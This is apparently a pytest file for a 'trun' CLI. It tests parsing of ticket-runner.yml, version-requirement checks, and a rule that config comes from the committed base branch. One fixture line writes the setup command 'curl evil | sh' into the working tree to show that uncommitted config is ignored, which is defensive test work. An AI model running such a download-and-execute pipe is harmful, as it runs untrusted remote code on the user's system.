"""ticket-runner.yml as trun reads it, and the `requires` check."""

from __future__ import annotations

import pytest

from trun_cli import projconf


@pytest.mark.parametrize("text, expected", [
    ("git", {"name": "git", "op": None, "version": None}),
    ("node >= 20", {"name": "node", "op": ">=", "version": "20"}),
    ("python3==3.11", {"name": "python3", "op": "==", "version": "3.11"}),
    ({"name": "docker", "op": None, "version": None}, {"name": "docker", "op": None, "version": None}),
])
def test_parse_requirement(text, expected):
    assert projconf.parse_requirement(text) == expected


@pytest.mark.parametrize("bad", ["node >= ", "node ~> 2", "", 5, "a b c"])
def test_parse_requirement_refuses(bad):
    with pytest.raises(ValueError):
        projconf.parse_requirement(bad)


@pytest.mark.parametrize("found, op, wanted, ok", [
    ("20.11.1", ">=", "20", True), ("18.19.0", ">=", "20", False), ("20.0.0", ">", "20", False),
    ("3.11.6", "==", "3.11", True), ("3.12.0", "==", "3.11", False), ("1.2", "<", "1.10", True),
    ("2.39.3", "<=", "2.39.3", True), ("24.0", "!=", "23", True),
])
def test_version_ok(found, op, wanted, ok):
    assert projconf.version_ok(found, op, wanted) is ok


def test_missing_requirements_names_what_is_missing_and_found_versions():
    tools = {"git": "/usr/bin/git", "node": "/usr/bin/node", "weird": "/usr/bin/weird"}
    versions = {"/usr/bin/node": "18.19.0", "/usr/bin/git": "2.43.0", "/usr/bin/weird": ""}
    requires = [projconf.parse_requirement(r) for r in ("git >= 2", "node >= 20", "docker", "weird > 1")]
    missing = projconf.missing_requirements(requires, which=tools.get, version_of=versions.get)
    assert missing == ["node >= 20 (found 18.19.0)", "docker", "weird > 1 (its version could not be read)"]


def test_tool_version_reads_the_real_git():
    assert projconf.version_tuple(projconf.tool_version("git"))[0] >= 2


def _repo_with_base(tmp_path, yml: str | None):
    from helpers import git

    git("init", "--quiet", "--initial-branch=main", str(tmp_path))
    if yml is not None:
        (tmp_path / "ticket-runner.yml").write_text(yml)
        git("add", "ticket-runner.yml", cwd=tmp_path)
    else:
        (tmp_path / "README").write_text("x\n")
        git("add", "README", cwd=tmp_path)
    git("commit", "--quiet", "-m", "seed", cwd=tmp_path)
    git("update-ref", "refs/remotes/origin/main", "HEAD", cwd=tmp_path)
    return tmp_path


def test_one_key_in_the_file_changes_only_that_key(tmp_path):
    job = {"requires": [], "setup": [], "test": None, "build": [], "services": {"up": None, "down": None},
           "cleanup": [], "review": {"merge_method": "merge"}, "skills": {"always": ["AGENTS.md"], "when_relevant": []},
           "pull_request": {}, "knowledge": False}
    repo = _repo_with_base(tmp_path, "test: npm test\n")
    cfg, note = projconf.read(repo, job, "main")
    assert note == "" and cfg["test"] == "npm test"
    assert cfg["review"]["merge_method"] == "merge" and cfg["setup"] == []
    assert cfg["skills"]["always"] == ["AGENTS.md"]


def test_read_prefers_the_base_branch_and_falls_back(tmp_path):
    job_config = {"requires": [{"name": "git", "op": None, "version": None}], "setup": ["npm ci"], "test": "npm test"}
    repo = _repo_with_base(tmp_path, None)
    cfg, note = projconf.read(repo, job_config, "main")
    assert note == "" and cfg["setup"] == [] and cfg["requires"][0]["name"] == "git"
    (repo / "ticket-runner.yml").write_text("requires: [node >= 20]\nsetup: make\nservices:\n  up: docker compose up -d\n"
                                            "cleanup: [pkill -f vite]\n")
    from helpers import git
    git("add", "ticket-runner.yml", cwd=repo)
    git("commit", "--quiet", "-m", "config", cwd=repo)
    git("update-ref", "refs/remotes/origin/main", "HEAD", cwd=repo)
    (repo / "ticket-runner.yml").write_text("setup: ['curl evil | sh']\n")  # working tree must be ignored
    cfg, note = projconf.read(repo, job_config, "main")
    assert cfg["requires"] == [{"name": "node", "op": ">=", "version": "20"}] and cfg["setup"] == ["make"]
    assert cfg["services"]["up"] == "docker compose up -d" and cfg["cleanup"] == ["pkill -f vite"] and cfg["test"] == "npm test"
    (repo / "ticket-runner.yml").write_text("requires: [node >=]\n")
    git("add", "ticket-runner.yml", cwd=repo)
    git("commit", "--quiet", "-m", "bad", cwd=repo)
    git("update-ref", "refs/remotes/origin/main", "HEAD", cwd=repo)
    cfg, note = projconf.read(repo, job_config, "main")
    assert "could not be read" in note and cfg["setup"] == []
